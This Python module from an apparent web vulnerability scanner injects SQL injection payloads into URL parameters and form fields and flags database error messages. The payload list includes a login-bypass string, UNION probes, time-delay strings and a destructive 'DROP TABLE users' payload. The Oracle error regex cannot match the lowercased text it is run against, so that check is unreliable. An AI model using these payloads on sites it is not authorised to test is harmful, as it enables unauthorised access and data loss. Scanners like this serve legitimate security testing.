"""
payloads/sqli.py
================
SQL Injection payloads, error-pattern signatures, and the detector
that applies them to URL query parameters and HTML forms.
"""

from __future__ import annotations

import re
import time
import urllib.parse
from typing import List, Tuple

from scanner.http_client import HttpClient
from scanner.findings    import Finding, FindingPrinter

# ── Payloads ──────────────────────────────────────────────────────────────────

PAYLOADS: List[str] = [
    # Basic syntax-breakers
    "'",
    "''",
    # Boolean-based
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    '" OR "1"="1',
    "') OR ('1'='1",
    # Destructive (won't actually execute on read-only connections, but triggers errors)
    "1; DROP TABLE users--",
    # ORDER BY probing (column-count detection)
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' ORDER BY 3--",
    # UNION-based
    "1 UNION SELECT null--",
    "1 UNION SELECT null,null--",
    # Auth bypass
    "admin'--",
    # Aggregation tricks
    "' HAVING 1=1--",
    "' GROUP BY columnnames having 1=1--",
    # Time-based (MSSQL / MySQL)
    "1; WAITFOR DELAY '0:0:5'--",
    "1 OR SLEEP(5)--",
]

# ── Error signatures ──────────────────────────────────────────────────────────

ERROR_PATTERNS: List[str] = [
    r"sql syntax",
    r"mysql_fetch",
    r"mysql_num_rows",
    r"ORA-\d{5}",                          # Oracle
    r"syntax error",
    r"unclosed quotation mark",
    r"microsoft ole db",
    r"odbc sql server",
    r"postgresql.*error",
    r"pg_query\(\)",
    r"sqlite3?\..*error",
    r"division by zero",
    r"invalid query",
    r"warning: mysql",
    r"supplied argument is not a valid mysql",
    r"you have an error in your sql",
    r"sqlstate\[",
    r"pdoexception",
    r"com\.mysql\.jdbc",
    r"org\.hibernate",
]

_SKIP_INPUT_TYPES = {"submit", "button", "image", "reset", "file", "checkbox", "radio"}


# ── Detector ──────────────────────────────────────────────────────────────────

class SQLiDetector:
    """
    Tests URL parameters and form fields for SQL injection
    by injecting payloads and looking for database error strings.
    """

    def __init__(
        self,
        client:   HttpClient,
        findings: List[Finding],
        delay:    float = 0.5,
    ) -> None:
        self._client   = client
        self._findings = findings
        self._delay    = delay
        self._printer  = FindingPrinter()

    # ── Public ────────────────────────────────────────────────────────────────

    def test_url(self, url: str) -> None:
        """Test each query parameter in *url* for SQLi."""
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        if not params:
            return

        for param in params:
            for payload in PAYLOADS:
                test_params = {k: v[0] for k, v in params.items()}
                test_params[param] = payload
                new_qs   = urllib.parse.urlencode(test_params)
                test_url = urllib.parse.urlunparse(parsed._replace(query=new_qs))

                resp = self._client.get(test_url)
                if resp is None:
                    continue

                hit, evidence = self._detect(resp.text)
                if hit:
                    f = Finding(
                        vuln_type="SQL Injection",
                        severity="HIGH",
                        url=test_url,
                        parameter=param,
                        payload=payload,
                        evidence=evidence,
                    )
                    self._findings.append(f)
                    self._printer.print_finding(f)
                    break          # confirmed — move on to the next parameter

                time.sleep(self._delay)

    def test_form(self, form: dict) -> None:
        """Test each text-like field in *form* for SQLi."""
        for field in form["inputs"]:
            if field["type"] in _SKIP_INPUT_TYPES:
                continue

            for payload in PAYLOADS:
                data = {f["name"]: f["value"] for f in form["inputs"]}
                data[field["name"]] = payload

                if form["method"] == "post":
                    resp = self._client.post(form["action"], data)
                else:
                    resp = self._client.get(form["action"], params=data)

                if resp is None:
                    continue

                hit, evidence = self._detect(resp.text)
                if hit:
                    f = Finding(
                        vuln_type="SQL Injection",
                        severity="HIGH",
                        url=form["action"],
                        parameter=field["name"],
                        payload=payload,
                        evidence=evidence,
                    )
                    self._findings.append(f)
                    self._printer.print_finding(f)
                    break

                time.sleep(self._delay)

    # ── Private ───────────────────────────────────────────────────────────────

    @staticmethod
    def _detect(body: str) -> Tuple[bool, str]:
        """Return (True, evidence_snippet) if a DB error pattern is found."""
        lower = body.lower()
        for pattern in ERROR_PATTERNS:
            m = re.search(pattern, lower)
            if m:
                start = max(0, m.start() - 40)
                end   = min(len(body), m.end() + 40)
                return True, body[start:end].strip()
        return False, ""
